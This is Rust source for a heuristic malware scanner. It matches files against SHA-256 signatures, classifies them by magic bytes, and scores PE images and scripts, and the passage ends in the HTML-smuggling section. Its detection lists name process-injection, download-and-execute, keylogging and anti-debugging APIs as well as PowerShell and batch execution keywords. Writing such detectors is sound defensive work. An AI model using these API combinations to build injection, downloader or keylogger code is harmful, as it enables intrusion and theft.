use goblin::pe::PE;
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, HashSet};
use std::fmt;
use std::fs::File;
use std::io::Read;
use std::path::Path;

pub const BLACKSHARD_SELF_TEST_SHA256: &str =
    "e316cf90429b8ac181a7006de57c3f4af0c75642caf24589b86f63c8798294f8";

const IMAGE_SCN_MEM_EXECUTE: u32 = 0x2000_0000;
const IMAGE_SCN_MEM_WRITE: u32 = 0x8000_0000;
const DEFAULT_MAX_READ_BYTES: usize = 64 * 1024 * 1024;
const DEFAULT_SCRIPT_SAMPLE_BYTES: usize = 1024 * 1024;
const DEFAULT_SUSPICIOUS_THRESHOLD: u8 = 55;
const MIN_SECTION_ENTROPY_BYTES: usize = 4 * 1024;
const HIGH_ENTROPY_THRESHOLD: f64 = 7.35;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Verdict {
    Clean,
    Suspicious,
    Malicious,
    Error,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ScriptLanguage {
    PowerShell,
    Batch,
    JavaScript,
    VisualBasic,
    Shell,
    Python,
    Generic,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ContentType {
    Empty,
    Pe32,
    Pe64,
    PeUnknown,
    Script(ScriptLanguage),
    Text,
    Pdf,
    Zip,
    Gzip,
    SevenZip,
    Rar,
    OleCompound,
    Lnk,
    Rtf,
    Elf,
    MachO,
    Binary,
    Unknown,
}

/// How much of a file the analysis covered, and why it stopped where it did. Whether a rescan
/// would repeat it, which decides what the real-time verdict cache may keep, is
/// `verdict_cache::repeats_on_rescan`: `TimedOut` covers every load-dependent give-up (a rule
/// timeout, the archive time budget, a failed AMSI call), the rest are fixed by the bytes.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum AnalysisCompleteness {
    Complete,

    PrefixOnly,
    PrefixAndTargetedRegions,
    ResourceLimitReached,
    ChangedDuringScan,
    TimedOut,
    UnsupportedFormat,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord)]
pub enum EvidenceSeverity {
    Informational,
    Low,
    Medium,
    High,
    Critical,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Evidence {
    pub code: &'static str,
    pub severity: EvidenceSeverity,
    pub risk_points: u8,
    pub description: String,
}

#[derive(Debug, Clone, PartialEq)]
pub struct ScanReport {
    pub verdict: Verdict,
    pub content_type: ContentType,
    pub risk_score: u8,

    pub confidence: u8,
    pub sha256: Option<String>,
    pub file_size: u64,
    pub bytes_scanned: usize,
    pub truncated: bool,
    pub analysis_completeness: AnalysisCompleteness,
    pub entropy: f64,
    pub evidence: Vec<Evidence>,
    pub error: Option<String>,
}

impl ScanReport {
    fn error(message: impl Into<String>, file_size: u64, bytes_scanned: usize) -> Self {
        let message = message.into();
        Self {
            verdict: Verdict::Error,
            content_type: ContentType::Unknown,
            risk_score: 0,
            confidence: 0,
            sha256: None,
            file_size,
            bytes_scanned,
            truncated: false,
            analysis_completeness: AnalysisCompleteness::ResourceLimitReached,
            entropy: 0.0,
            evidence: vec![Evidence {
                code: "scan.io_error",
                severity: EvidenceSeverity::High,
                risk_points: 0,
                description: message.clone(),
            }],
            error: Some(message),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ScanConfig {
    pub max_read_bytes: usize,

    pub max_script_sample_bytes: usize,

    pub suspicious_threshold: u8,
}

impl Default for ScanConfig {
    fn default() -> Self {
        Self {
            max_read_bytes: DEFAULT_MAX_READ_BYTES,
            max_script_sample_bytes: DEFAULT_SCRIPT_SAMPLE_BYTES,
            suspicious_threshold: DEFAULT_SUSPICIOUS_THRESHOLD,
        }
    }
}

impl ScanConfig {
    pub fn validate(&self) -> Result<(), ConfigError> {
        if self.max_read_bytes == 0 || self.max_read_bytes == usize::MAX {
            return Err(ConfigError("max_read_bytes must be in 1..usize::MAX"));
        }
        if self.max_script_sample_bytes == 0 {
            return Err(ConfigError("max_script_sample_bytes must be non-zero"));
        }
        if self.suspicious_threshold == 0 || self.suspicious_threshold > 100 {
            return Err(ConfigError("suspicious_threshold must be in 1..=100"));
        }
        Ok(())
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ConfigError(&'static str);

impl fmt::Display for ConfigError {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        formatter.write_str(self.0)
    }
}

impl std::error::Error for ConfigError {}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExactSignature {
    pub name: String,
    pub family: Option<String>,
    pub automatic_quarantine_eligible: bool,
}

#[derive(Debug, Clone)]
pub struct SignatureDatabase {
    exact_sha256: BTreeMap<[u8; 32], ExactSignature>,
    compact_sha256: Vec<[u8; 32]>,
    compact_prefix_offsets: Vec<u32>,
    compact_signature: Option<ExactSignature>,
}

impl Default for SignatureDatabase {
    fn default() -> Self {
        let mut database = Self::empty();
        database
            .insert_sha256_hex(
                BLACKSHARD_SELF_TEST_SHA256,
                "blackshard-harmless-self-test",
                Some("Test".to_owned()),
            )
            .expect("the built-in blackshard self-test digest is valid");
        database
    }
}

impl SignatureDatabase {
    pub fn empty() -> Self {
        Self {
            exact_sha256: BTreeMap::new(),
            compact_sha256: Vec::new(),
            compact_prefix_offsets: Vec::new(),
            compact_signature: None,
        }
    }

    pub fn len(&self) -> usize {
        self.exact_sha256.len() + self.compact_sha256.len()
    }

    pub fn is_empty(&self) -> bool {
        self.exact_sha256.is_empty() && self.compact_sha256.is_empty()
    }

    pub fn insert_sha256_hex(
        &mut self,
        digest: &str,
        name: impl Into<String>,
        family: Option<String>,
    ) -> Result<Option<ExactSignature>, SignatureError> {
        let digest = parse_sha256_hex(digest)?;
        Ok(self.exact_sha256.insert(
            digest,
            ExactSignature {
                name: name.into(),
                family,
                automatic_quarantine_eligible: true,
            },
        ))
    }

    pub fn lookup(&self, digest: &[u8; 32]) -> Option<&ExactSignature> {
        if let Some(signature) = self.exact_sha256.get(digest) {
            return Some(signature);
        }
        let prefix = usize::from(u16::from_be_bytes([digest[0], digest[1]]));
        let offsets = self.compact_prefix_offsets.get(prefix..=prefix + 1)?;
        let start = offsets[0] as usize;
        let end = offsets[1] as usize;
        self.compact_sha256[start..end]
            .binary_search(digest)
            .ok()
            .and(self.compact_signature.as_ref())
    }

    pub fn replace_compact_sha256(
        &mut self,
        digests: Vec<[u8; 32]>,
        name: impl Into<String>,
        family: Option<String>,
    ) -> Result<(), SignatureError> {
        if digests.windows(2).any(|window| window[0] >= window[1]) {
            return Err(SignatureError(
                "compact SHA-256 corpus must be strictly sorted and unique".to_owned(),
            ));
        }
        if digests.len() > u32::MAX as usize {
            return Err(SignatureError(
                "compact SHA-256 corpus exceeds the index capacity".to_owned(),
            ));
        }

        let mut offsets = vec![0u32; 65_537];
        for digest in &digests {
            let prefix = usize::from(u16::from_be_bytes([digest[0], digest[1]]));
            offsets[prefix + 1] += 1;
        }
        for index in 1..offsets.len() {
            offsets[index] += offsets[index - 1];
        }

        self.compact_sha256 = digests;
        self.compact_prefix_offsets = offsets;
        self.compact_signature = Some(ExactSignature {
            name: name.into(),
            family,
            automatic_quarantine_eligible: false,
        });
        Ok(())
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SignatureError(pub String);

impl fmt::Display for SignatureError {
    fn fmt(&self, formatter: &mut fmt::Formatter<'_>) -> fmt::Result {
        formatter.write_str(&self.0)
    }
}

impl std::error::Error for SignatureError {}

#[derive(Debug, Clone, Default)]
pub struct ScanEngine {
    config: ScanConfig,
    signatures: SignatureDatabase,
}

impl ScanEngine {
    pub fn new(config: ScanConfig, signatures: SignatureDatabase) -> Result<Self, ConfigError> {
        config.validate()?;
        Ok(Self { config, signatures })
    }

    pub fn config(&self) -> &ScanConfig {
        &self.config
    }

    pub fn signatures(&self) -> &SignatureDatabase {
        &self.signatures
    }

    pub fn scan_path(&self, path: impl AsRef<Path>) -> ScanReport {
        let path = path.as_ref();
        let file = match File::open(path) {
            Ok(file) => file,
            Err(error) => {
                return ScanReport::error(
                    format!("could not open {}: {error}", path.display()),
                    0,
                    0,
                )
            }
        };
        let declared_size = file.metadata().ok().map(|metadata| metadata.len());
        self.scan_reader(file, declared_size)
    }

    pub fn scan_reader<R: Read>(&self, reader: R, declared_size: Option<u64>) -> ScanReport {
        let mut hasher = Sha256::new();
        let mut prefix = Vec::with_capacity(
            declared_size
                .unwrap_or(0)
                .min(self.config.max_read_bytes as u64) as usize,
        );
        let mut buffer = [0u8; 64 * 1024];
        let mut total_read = 0u64;
        let mut io_error = None;

        let limit = self.config.max_read_bytes as u64 + 1;
        let mut bounded_reader = reader.take(limit);

        loop {
            let n = match bounded_reader.read(&mut buffer) {
                Ok(0) => break,
                Ok(n) => n,
                Err(error) => {
                    io_error = Some(error);
                    break;
                }
            };
            hasher.update(&buffer[..n]);

            if prefix.len() < self.config.max_read_bytes {
                let needed = self.config.max_read_bytes - prefix.len();
                let to_copy = n.min(needed);
                prefix.extend_from_slice(&buffer[..to_copy]);
            }
            total_read += n as u64;
        }

        if let Some(ref error) = io_error {
            if prefix.is_empty() {
                return ScanReport::error(
                    format!("could not read candidate: {error}"),
                    declared_size.unwrap_or(total_read),
                    0,
                );
            }
        }

        let file_size = declared_size
            .map(|size| size.max(total_read))
            .unwrap_or(total_read);
        let truncated_prefix = total_read > self.config.max_read_bytes as u64;
        let full_digest = if io_error.is_none() && !truncated_prefix {
            Some(hasher.finalize().into())
        } else {
            None
        };

        let completeness = if io_error.is_some() {
            AnalysisCompleteness::ResourceLimitReached
        } else if truncated_prefix {
            AnalysisCompleteness::PrefixOnly
        } else {
            AnalysisCompleteness::Complete
        };

        self.analyze_internal(
            &prefix,
            file_size,
            prefix.len(),
            truncated_prefix,
            full_digest,
            completeness,
        )
    }

    pub fn scan_bytes(&self, bytes: &[u8]) -> ScanReport {
        self.scan_sample(bytes, bytes.len() as u64)
    }

    pub fn scan_sample(&self, bytes: &[u8], declared_size: u64) -> ScanReport {
        let sample = &bytes[..bytes.len().min(self.config.max_read_bytes)];
        let file_size = declared_size.max(bytes.len() as u64);
        let truncated_prefix =
            bytes.len() > self.config.max_read_bytes || file_size > bytes.len() as u64;

        let full_digest = (!truncated_prefix).then(|| sha256(bytes));
        let completeness = if truncated_prefix {
            AnalysisCompleteness::PrefixAndTargetedRegions
        } else {
            AnalysisCompleteness::Complete
        };

        self.analyze_internal(
            sample,
            file_size,
            bytes.len(),
            truncated_prefix,
            full_digest,
            completeness,
        )
    }

    /// Analyses `sample`, the start of a file of `file_size` bytes, whose whole-file SHA-256 the
    /// caller has already computed by streaming the entire file.
    ///
    /// The expensive analysis stays bounded by the sample, but signature lookups use the real
    /// digest, so padding a known sample past the read limit no longer hides it.
    pub fn scan_sample_with_digest(
        &self,
        sample: &[u8],
        file_size: u64,
        whole_file_sha256: [u8; 32],
    ) -> ScanReport {
        let sample = &sample[..sample.len().min(self.config.max_read_bytes)];
        let file_size = file_size.max(sample.len() as u64);
        let truncated = file_size > sample.len() as u64;
        self.analyze_internal(
            sample,
            file_size,
            sample.len(),
            truncated,
            Some(whole_file_sha256),
            if truncated {
                AnalysisCompleteness::PrefixAndTargetedRegions
            } else {
                AnalysisCompleteness::Complete
            },
        )
    }

    fn analyze_internal(
        &self,
        bytes: &[u8],
        file_size: u64,
        bytes_scanned: usize,
        truncated: bool,
        full_digest: Option<[u8; 32]>,
        analysis_completeness: AnalysisCompleteness,
    ) -> ScanReport {
        let entropy = shannon_entropy(bytes);
        let mut content_type = classify_content(bytes, self.config.max_script_sample_bytes);
        let sha256 = full_digest.as_ref().map(hex_sha256);
        let mut evidence = Vec::new();
        let mut exact_match = false;

        if let Some(digest) = &full_digest {
            if let Some(signature) = self.signatures.lookup(digest) {
                exact_match = true;
                let family = signature
                    .family
                    .as_deref()
                    .map(|family| format!(" ({family})"))
                    .unwrap_or_default();
                push_evidence(
                    &mut evidence,
                    if signature.automatic_quarantine_eligible {
                        "signature.exact_sha256"
                    } else {
                        "signature.reputation_sha256"
                    },
                    EvidenceSeverity::Critical,
                    100,
                    format!("matched exact signature {}{family}", signature.name),
                );
            }
        } else {
            push_evidence(
                &mut evidence,
                "scan.truncated",
                EvidenceSeverity::Informational,
                0,
                format!(
                    "file exceeded the {}-byte scan limit; whole-file signatures were skipped",
                    self.config.max_read_bytes
                ),
            );
        }

        match content_type {
            ContentType::Pe32 | ContentType::Pe64 | ContentType::PeUnknown => {
                analyze_pe(bytes, file_size, &mut content_type, &mut evidence)
            }
            ContentType::Script(_) => {
                analyze_script(bytes, self.config.max_script_sample_bytes, &mut evidence)
            }
            ContentType::Pdf => analyze_pdf(bytes, &mut evidence),
            ContentType::Lnk => analyze_lnk(bytes, &mut evidence),
            ContentType::Rtf => analyze_rtf(bytes, &mut evidence),
            _ => {
                if entropy >= HIGH_ENTROPY_THRESHOLD && bytes.len() >= MIN_SECTION_ENTROPY_BYTES {
                    push_evidence(
                        &mut evidence,
                        "entropy.high_uncontextualized",
                        EvidenceSeverity::Informational,
                        0,
                        format!(
                            "high overall entropy ({entropy:.2}); not risky without corroboration"
                        ),
                    );
                }
            }
        }

        if matches!(content_type, ContentType::Script(_) | ContentType::Text) {
            analyze_html_smuggling(bytes, &mut evidence);
        }

        let heuristic_score = evidence
            .iter()
            .filter(|item| item.code != "signature.exact_sha256")
            .fold(0u16, |total, item| {
                total.saturating_add(item.risk_points as u16)
            })
            .min(100) as u8;
        let risk_score = if exact_match { 100 } else { heuristic_score };
        let verdict = if exact_match {
            Verdict::Malicious
        } else if heuristic_score >= self.config.suspicious_threshold {
            Verdict::Suspicious
        } else {
            Verdict::Clean
        };
        let confidence = verdict_confidence(
            verdict,
            heuristic_score,
            self.config.suspicious_threshold,
            truncated,
            &evidence,
        );

        ScanReport {
            verdict,
            content_type,
            risk_score,
            confidence,
            sha256,
            file_size,
            bytes_scanned,
            truncated,
            analysis_completeness,
            entropy,
            evidence,
            error: None,
        }
    }
}

pub fn shannon_entropy(bytes: &[u8]) -> f64 {
    if bytes.is_empty() {
        return 0.0;
    }
    let mut frequencies = [0usize; 256];
    for &byte in bytes {
        frequencies[byte as usize] += 1;
    }
    let length = bytes.len() as f64;
    frequencies
        .iter()
        .filter(|&&count| count != 0)
        .map(|&count| {
            let probability = count as f64 / length;
            -probability * probability.log2()
        })
        .sum()
}

fn sha256(bytes: &[u8]) -> [u8; 32] {
    Sha256::digest(bytes).into()
}

fn hex_sha256(digest: &[u8; 32]) -> String {
    use std::fmt::Write;
    let mut encoded = String::with_capacity(64);
    for byte in digest {
        write!(&mut encoded, "{byte:02x}").expect("writing to a String cannot fail");
    }
    encoded
}

fn parse_sha256_hex(value: &str) -> Result<[u8; 32], SignatureError> {
    if value.len() != 64 {
        return Err(SignatureError(
            "a SHA-256 digest must contain exactly 64 hexadecimal characters".to_owned(),
        ));
    }
    let mut digest = [0u8; 32];
    for (index, pair) in value.as_bytes().as_chunks::<2>().0.iter().enumerate() {
        let high = hex_nibble(pair[0]).ok_or_else(|| {
            SignatureError(format!(
                "invalid hexadecimal digit at position {}",
                index * 2
            ))
        })?;
        let low = hex_nibble(pair[1]).ok_or_else(|| {
            SignatureError(format!(
                "invalid hexadecimal digit at position {}",
                index * 2 + 1
            ))
        })?;
        digest[index] = (high << 4) | low;
    }
    Ok(digest)
}

fn hex_nibble(byte: u8) -> Option<u8> {
    match byte {
        b'0'..=b'9' => Some(byte - b'0'),
        b'a'..=b'f' => Some(byte - b'a' + 10),
        b'A'..=b'F' => Some(byte - b'A' + 10),
        _ => None,
    }
}

fn classify_content(bytes: &[u8], text_limit: usize) -> ContentType {
    if bytes.is_empty() {
        return ContentType::Empty;
    }
    if bytes.starts_with(b"MZ") {
        return match PE::parse(bytes) {
            Ok(pe) if pe.is_64 => ContentType::Pe64,
            Ok(_) => ContentType::Pe32,
            Err(_) => ContentType::PeUnknown,
        };
    }
    if bytes.starts_with(b"%PDF-") {
        return ContentType::Pdf;
    }
    if bytes.starts_with(b"{\\rtf") {
        return ContentType::Rtf;
    }
    if crate::lnk::is_shortcut(bytes) {
        return ContentType::Lnk;
    }
    if bytes.starts_with(b"PK\x03\x04")
        || bytes.starts_with(b"PK\x05\x06")
        || bytes.starts_with(b"PK\x07\x08")
    {
        return ContentType::Zip;
    }
    if bytes.starts_with(&[0x1f, 0x8b]) {
        return ContentType::Gzip;
    }
    if bytes.starts_with(&[0x37, 0x7a, 0xbc, 0xaf, 0x27, 0x1c]) {
        return ContentType::SevenZip;
    }
    if bytes.starts_with(b"Rar!\x1a\x07\x00") || bytes.starts_with(b"Rar!\x1a\x07\x01\x00") {
        return ContentType::Rar;
    }
    if bytes.starts_with(&[0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]) {
        return ContentType::OleCompound;
    }
    if bytes.starts_with(b"\x7fELF") {
        return ContentType::Elf;
    }
    if bytes.len() >= 4 {
        let magic = u32::from_be_bytes(bytes[..4].try_into().expect("four-byte slice"));
        if matches!(magic, 0xfeedface | 0xfeedfacf | 0xcefaedfe | 0xcffaedfe) {
            return ContentType::MachO;
        }
    }

    let sample = &bytes[..bytes.len().min(text_limit)];
    if let Some(text) = decode_probable_text(sample) {
        let lower = text.to_ascii_lowercase();
        if let Some(language) = identify_script_language(&lower) {
            ContentType::Script(language)
        } else {
            ContentType::Text
        }
    } else {
        ContentType::Binary
    }
}

fn decode_probable_text(bytes: &[u8]) -> Option<String> {
    if bytes.is_empty() {
        return Some(String::new());
    }
    if bytes.starts_with(&[0xff, 0xfe]) || looks_utf16_le(bytes) {
        let start = usize::from(bytes.starts_with(&[0xff, 0xfe]));
        let start = start * 2;
        let units: Vec<u16> = bytes[start..]
            .as_chunks::<2>()
            .0
            .iter()
            .map(|pair| u16::from_le_bytes(*pair))
            .collect();
        let text = String::from_utf16_lossy(&units);
        return is_probable_text(&text).then_some(text);
    }
    let text = std::str::from_utf8(bytes)
        .ok()?
        .trim_start_matches('\u{feff}');
    is_probable_text(text).then(|| text.to_owned())
}

fn looks_utf16_le(bytes: &[u8]) -> bool {
    if bytes.len() < 8 {
        return false;
    }
    let pairs = bytes.as_chunks::<2>().0.iter().take(256);
    let mut total = 0usize;
    let mut zero_high = 0usize;
    for pair in pairs {
        total += 1;
        if pair[1] == 0 && pair[0] != 0 {
            zero_high += 1;
        }
    }
    total >= 4 && zero_high * 100 / total >= 60
}

fn is_probable_text(text: &str) -> bool {
    if text.is_empty() {
        return true;
    }
    let mut acceptable = 0usize;
    let mut total = 0usize;
    for character in text.chars().take(4096) {
        total += 1;
        if !character.is_control() || matches!(character, '\n' | '\r' | '\t') {
            acceptable += 1;
        }
    }
    total != 0 && acceptable * 100 / total >= 90
}

fn identify_script_language(lower: &str) -> Option<ScriptLanguage> {
    // An HTML application runs with the user's full rights, unlike a page in a browser.
    if lower.contains("<hta:application") {
        return Some(ScriptLanguage::Generic);
    }
    if lower.starts_with("#!") {
        let first_line = lower.lines().next().unwrap_or_default();
        if first_line.contains("powershell") || first_line.contains("pwsh") {
            return Some(ScriptLanguage::PowerShell);
        }
        if first_line.contains("python") {
            return Some(ScriptLanguage::Python);
        }
        if first_line.contains("sh") {
            return Some(ScriptLanguage::Shell);
        }
        return Some(ScriptLanguage::Generic);
    }
    if contains_any(
        lower,
        &[
            "invoke-expression",
            "invoke-webrequest",
            "write-output",
            "new-object ",
            "get-childitem",
            "set-executionpolicy",
            "$env:",
            "param(",
        ],
    ) {
        return Some(ScriptLanguage::PowerShell);
    }
    if contains_any(lower, &["@echo off", "setlocal", "%~dp0", "cmd.exe /c"]) {
        return Some(ScriptLanguage::Batch);
    }
    if contains_any(
        lower,
        &[
            "wscript.createobject",
            "createobject(\"wscript",
            "sub main",
            "end sub",
        ],
    ) {
        return Some(ScriptLanguage::VisualBasic);
    }
    if contains_any(
        lower,
        &["function ", "=>", "document.", "require(", "wscript."],
    ) && contains_any(lower, &["var ", "let ", "const ", "function ", "wscript."])
    {
        return Some(ScriptLanguage::JavaScript);
    }
    None
}

/// `bytes` is all of the file, or for a file over the read limit only its first part; `file_size`
/// is the size of the whole file. A large, perfectly valid binary must not look malformed because
/// its sections or directories run past the part that was read.
fn analyze_pe(
    bytes: &[u8],
    file_size: u64,
    content_type: &mut ContentType,
    evidence: &mut Vec<Evidence>,
) {
    let truncated = file_size > bytes.len() as u64;
    let pe = match PE::parse(bytes) {
        Ok(pe) => pe,
        Err(error) if truncated => {
            push_evidence(
                evidence,
                "pe.unparsed_prefix",
                EvidenceSeverity::Informational,
                0,
                format!(
                    "the first {} bytes of this {file_size}-byte PE could not be parsed on their own: {error}",
                    bytes.len()
                ),
            );
            *content_type = ContentType::PeUnknown;
            return;
        }
        Err(error) => {
            *content_type = ContentType::PeUnknown;
            if let Some(kind) = legacy_executable_kind(bytes) {
                // 16-bit Windows and OS/2 programs ship with Windows itself (compobj.dll and
                // others); they are not malformed, just not PE.
                push_evidence(
                    evidence,
                    "pe.legacy_executable",
                    EvidenceSeverity::Informational,
                    0,
                    format!("MZ file is a {kind} executable, not a PE image"),
                );
            } else if pe_headers_are_plausible(bytes) {
                // The headers are sound but a table behind them did not parse: some real
                // programs (installers, launchers) have an odd directory. Not enough alone.
                push_evidence(
                    evidence,
                    "pe.structure_unreadable",
                    EvidenceSeverity::Low,
                    30,
                    format!("PE headers are valid but a directory could not be read: {error}"),
                );
            } else {
                push_evidence(
                    evidence,
                    "pe.malformed",
                    EvidenceSeverity::High,
                    55,
                    format!("MZ-marked file is not a structurally valid PE image: {error}"),
                );
            }
            return;
        }
    };
    *content_type = if pe.is_64 {
        ContentType::Pe64
    } else {
        ContentType::Pe32
    };

    if pe.sections.is_empty() {
        push_evidence(
            evidence,
            "pe.no_sections",
            EvidenceSeverity::High,
            35,
            "PE image has no sections".to_owned(),
        );
    } else if pe.sections.len() > 32 {
        push_evidence(
            evidence,
            "pe.excessive_sections",
            EvidenceSeverity::Medium,
            15,
            format!("PE image has an unusual {} sections", pe.sections.len()),
        );
    }

    let mut entry_section_found = pe.entry == 0;
    let mut executable_high_entropy = false;
    let mut high_entropy_sections = Vec::new();
    let mut packed_section_name = false;
    let mut last_raw_end = 0usize;

    for section in &pe.sections {
        let name = section
            .name()
            .unwrap_or_default()
            .trim_matches('\0')
            .to_ascii_lowercase();
        let executable = section.characteristics & IMAGE_SCN_MEM_EXECUTE != 0;
        let writable = section.characteristics & IMAGE_SCN_MEM_WRITE != 0;
        let virtual_start = section.virtual_address as usize;
        let virtual_span = (section.virtual_size as usize).max(section.size_of_raw_data as usize);
        let entry = pe.entry as usize;
        if entry >= virtual_start && entry < virtual_start.saturating_add(virtual_span) {
            entry_section_found = true;
            if writable {
                push_evidence(
                    evidence,
                    "pe.entrypoint_writable",
                    EvidenceSeverity::High,
                    20,
                    format!("entry point lies in writable section {name:?}"),
                );
            }
        }

        if executable && writable {
            push_evidence(
                evidence,
                "pe.writable_executable_section",
                EvidenceSeverity::Medium,
                18,
                format!("section {name:?} is both writable and executable"),
            );
        }

        if is_packer_section_name(&name) {
            packed_section_name = true;
            push_evidence(
                evidence,
                "pe.packer_section_name",
                EvidenceSeverity::Medium,
                20,
                format!("section name {name:?} is associated with executable packers"),
            );
        }

        let raw_start = section.pointer_to_raw_data as usize;
        let raw_size = section.size_of_raw_data as usize;
        let Some(raw_end) = raw_start.checked_add(raw_size) else {
            push_evidence(
                evidence,
                "pe.invalid_section_bounds",
                EvidenceSeverity::High,
                25,
                format!("section {name:?} has overflowing raw bounds"),
            );
            continue;
        };
        last_raw_end = last_raw_end.max(raw_end);
        if raw_end > bytes.len() && raw_end as u64 <= file_size {
            // In the file, just beyond the part that was read.
            continue;
        }
        if raw_end > bytes.len() {
            push_evidence(
                evidence,
                "pe.invalid_section_bounds",
                EvidenceSeverity::High,
                25,
                format!("section {name:?} extends beyond the available file data"),
            );
            continue;
        }
        if executable && raw_size >= MIN_SECTION_ENTROPY_BYTES {
            let entropy = shannon_entropy(&bytes[raw_start..raw_end]);
            if entropy >= HIGH_ENTROPY_THRESHOLD {
                executable_high_entropy = true;
                high_entropy_sections.push(format!("{name:?} ({entropy:.2})"));
            }
        }
    }

    //
    // Encrypted code is one fact however many sections it spans. Counted per section, Windows'
    // own license driver (ClipSp.sys, four encrypted sections) reached the suspicious threshold on
    // entropy alone, which never convicts anything by itself.
    //
    if !high_entropy_sections.is_empty() {
        push_evidence(
            evidence,
            "pe.high_entropy_executable_section",
            EvidenceSeverity::Medium,
            15,
            format!(
                "executable section{} {} {} high entropy",
                if high_entropy_sections.len() == 1 {
                    ""
                } else {
                    "s"
                },
                high_entropy_sections.join(", "),
                if high_entropy_sections.len() == 1 {
                    "has"
                } else {
                    "have"
                }
            ),
        );
    }

    if !entry_section_found {
        push_evidence(
            evidence,
            "pe.entrypoint_outside_sections",
            EvidenceSeverity::High,
            25,
            "entry point does not lie in any declared section".to_owned(),
        );
    }

    if last_raw_end < bytes.len() {
        let overlay_size = bytes.len() - last_raw_end;
        if overlay_size >= 1024 * 1024
            && overlay_size * 100 / bytes.len().max(1) >= 30
            && (packed_section_name || executable_high_entropy)
        {
            push_evidence(
                evidence,
                "pe.large_overlay_with_packing",
                EvidenceSeverity::Low,
                8,
                format!("packed-looking PE has a {}-byte overlay", overlay_size),
            );
        }
    }

    analyze_pe_imports(&pe, evidence);
}

fn new_header_offset(bytes: &[u8]) -> Option<usize> {
    let raw = bytes.get(0x3c..0x40)?;
    let offset = u32::from_le_bytes(raw.try_into().ok()?) as usize;
    (offset >= 0x40).then_some(offset)
}

/// The kind of a non-PE "new executable" behind a DOS header, when its signature says so.
fn legacy_executable_kind(bytes: &[u8]) -> Option<&'static str> {
    let offset = new_header_offset(bytes)?;
    match bytes.get(offset..offset.checked_add(2)?)? {
        b"NE" => Some("16-bit Windows (NE)"),
        b"LE" | b"LX" => Some("OS/2 or VxD (LE/LX)"),
        _ => None,
    }
}

/// Whether the PE signature, COFF header and section table fit in the file and agree with each
/// other, so a failure to read a directory behind them says little.
fn pe_headers_are_plausible(bytes: &[u8]) -> bool {
    let Some(offset) = new_header_offset(bytes) else {
        return false;
    };
    let Some(coff) = bytes.get(offset..offset.saturating_add(24)) else {
        return false;
    };
    if &coff[..4] != b"PE\0\0" {
        return false;
    }
    let sections = u16::from_le_bytes([coff[6], coff[7]]) as usize;
    let optional = u16::from_le_bytes([coff[20], coff[21]]) as usize;
    let table_end = offset
        .saturating_add(24)
        .saturating_add(optional)
        .saturating_add(sections.saturating_mul(40));
    (1..=96).contains(&sections) && optional >= 96 && table_end <= bytes.len()
}

fn analyze_pe_imports(pe: &PE<'_>, evidence: &mut Vec<Evidence>) {
    let imports: HashSet<String> = pe
        .imports
        .iter()
        .map(|import| import.name.to_ascii_lowercase())
        .collect();

    analyze_import_set(&imports, evidence);
}

fn analyze_import_set(imports: &HashSet<String>, evidence: &mut Vec<Evidence>) {
    if imports.is_empty() {
        push_evidence(
            evidence,
            "pe.no_imports",
            EvidenceSeverity::Low,
            6,
            "PE image has no resolved imports; this can indicate static linking or packing"
                .to_owned(),
        );
    }

    let injection_stages = [
        has_import(imports, &["virtualallocex", "ntallocatevirtualmemory"]),
        has_import(imports, &["writeprocessmemory", "ntwritevirtualmemory"]),
        has_import(
            imports,
            &[
                "createremotethread",
                "ntcreatethreadex",
                "queueuserapc",
                "setthreadcontext",
            ],
        ),
    ]
    .into_iter()
    .filter(|present| *present)
    .count();
    if injection_stages >= 2 {
        let points = if injection_stages == 3 { 38 } else { 25 };
        push_evidence(
            evidence,
            "pe.process_injection_capability",
            EvidenceSeverity::High,
            points,
            format!("imports cover {injection_stages} distinct process-injection stages"),
        );
    }

    let downloads = has_import(
        imports,
        &[
            "urldownloadtofilea",
            "urldownloadtofilew",
            "internetreadfile",
            "winhttpreaddata",
            "wininetreadfile",
        ],
    );
    let executes = has_import(
        imports,
        &[
            "createprocessa",
            "createprocessw",
            "winexec",
            "shellexecutea",
            "shellexecutew",
        ],
    );
    if downloads && executes {
        push_evidence(
            evidence,
            "pe.download_and_execute_capability",
            EvidenceSeverity::Medium,
            22,
            "imports combine download and process-execution capabilities".to_owned(),
        );
    }

    if has_import(imports, &["getasynckeystate", "getkeystate"])
        && has_import(
            imports,
            &[
                "setwindowshookexa",
                "setwindowshookexw",
                "getforegroundwindow",
            ],
        )
    {
        push_evidence(
            evidence,
            "pe.input_capture_capability",
            EvidenceSeverity::Medium,
            18,
            "imports combine keyboard-state and input-hook/window-tracking APIs".to_owned(),
        );
    }

    let anti_debug_count = [
        "isdebuggerpresent",
        "checkremotedebuggerpresent",
        "ntqueryinformationprocess",
        "outputdebugstringa",
        "outputdebugstringw",
    ]
    .iter()
    .filter(|name| imports.contains(**name))
    .count();
    if anti_debug_count >= 2 {
        push_evidence(
            evidence,
            "pe.anti_debug_cluster",
            EvidenceSeverity::Low,
            10,
            format!("imports contain {anti_debug_count} anti-debugging APIs"),
        );
    }
}

fn has_import(imports: &HashSet<String>, names: &[&str]) -> bool {
    names.iter().any(|name| imports.contains(*name))
}

fn is_packer_section_name(name: &str) -> bool {
    matches!(
        name,
        "upx0"
            | "upx1"
            | "upx2"
            | ".upx0"
            | ".upx1"
            | ".packed"
            | ".aspack"
            | ".adata"
            | ".vmp0"
            | ".vmp1"
            | ".themida"
    )
}

/// The largest page searched for HTML smuggling: payloads run to megabytes, and the markers that
/// hand them to the browser often come after them, past the sample other script checks read.
const MAX_SMUGGLING_PAGE_BYTES: usize = 20 * 1024 * 1024;

/// How long a run of base64 a smuggled payload is at least: 1.5 KB decoded.
const MIN_SMUGGLED_PAYLOAD: usize = 2000;

/// How far into a file that does not start with markup its first page tag may be, for it to be
/// taken for a page.
